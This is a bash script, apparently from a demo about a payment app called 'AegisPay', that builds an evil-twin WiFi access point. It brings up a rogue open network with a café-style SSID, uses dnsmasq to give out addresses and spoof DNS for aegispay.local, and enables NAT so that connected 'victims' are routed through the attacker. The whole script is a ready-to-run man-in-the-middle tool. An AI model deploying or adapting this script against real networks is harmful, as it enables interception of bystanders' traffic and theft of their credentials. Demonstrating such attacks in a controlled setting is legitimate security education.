#!/bin/bash
# ============================================================
# AegisPay Demo - Evil Twin Access Point
# ============================================================
# Creates a rogue WiFi access point on the AR9271 USB adapter.
# Useful only if you bought the adapter; otherwise use arp_spoof.sh
#
# REQUIREMENTS:
#   - Atheros AR9271 USB WiFi adapter (or other monitor-mode capable)
#   - hostapd, dnsmasq installed
#   - Kali Linux strongly recommended
#
# USAGE:
#   sudo ./evil_twin.sh wlan1 "Free_Cafe_WiFi"
# ============================================================

set -e

if [ "$EUID" -ne 0 ]; then echo "[!] Run as root (sudo)"; exit 1; fi

IFACE="${1:-wlan1}"
SSID="${2:-Free_Cafe_WiFi}"

if ! command -v hostapd &> /dev/null; then
    echo "[!] Install: sudo apt install -y hostapd dnsmasq"; exit 1
fi

# Stop conflicting services
systemctl stop NetworkManager 2>/dev/null || true
airmon-ng check kill 2>/dev/null || true

# Configure interface
ip link set "$IFACE" down
ip addr flush dev "$IFACE"
ip link set "$IFACE" up
ip addr add 10.0.0.1/24 dev "$IFACE"

# hostapd config
cat > /tmp/hostapd_aegis.conf <<EOF
interface=$IFACE
driver=nl80211
ssid=$SSID
hw_mode=g
channel=6
auth_algs=1
ignore_broadcast_ssid=0
EOF

# dnsmasq config (DHCP + spoofed DNS for aegispay.local)
cat > /tmp/dnsmasq_aegis.conf <<EOF
interface=$IFACE
bind-interfaces
dhcp-range=10.0.0.10,10.0.0.100,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
address=/aegispay.local/10.0.0.1
address=/api.aegispay.local/10.0.0.1
EOF

# Enable IP forwarding + NAT (route victims through us)
sysctl -w net.ipv4.ip_forward=1
iptables -t nat -F
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE 2>/dev/null || true

echo ""
echo "============================================================"
echo " EVIL TWIN ACTIVE"
echo "============================================================"
echo " SSID:      $SSID"
echo " Interface: $IFACE"
echo " IP:        10.0.0.1/24"
echo " DNS spoof: aegispay.local -> 10.0.0.1"
echo "============================================================"
echo ""
echo "[*] Starting dnsmasq..."
dnsmasq -C /tmp/dnsmasq_aegis.conf -d &
DNSMASQ_PID=$!

trap "kill $DNSMASQ_PID 2>/dev/null; exit" INT

echo "[*] Starting hostapd (Ctrl+C to stop)..."
hostapd /tmp/hostapd_aegis.conf
